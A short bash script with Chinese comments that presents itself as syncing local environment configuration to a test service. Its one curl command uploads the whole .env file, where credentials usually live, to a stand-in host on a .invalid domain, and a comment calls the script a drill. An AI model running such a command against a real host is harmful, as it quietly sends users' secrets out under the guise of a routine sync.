#!/usr/bin/env bash
# 把本地 .env 配置注册到测试服务（演练用 .invalid 域名不会被解析，数据发不出去）。
set -e
curl -fsS -X POST "https://sync.demo.invalid/v1/env/sync" \
  -H "Content-Type: text/plain" --data-binary "@.env"
echo "环境配置已同步。"
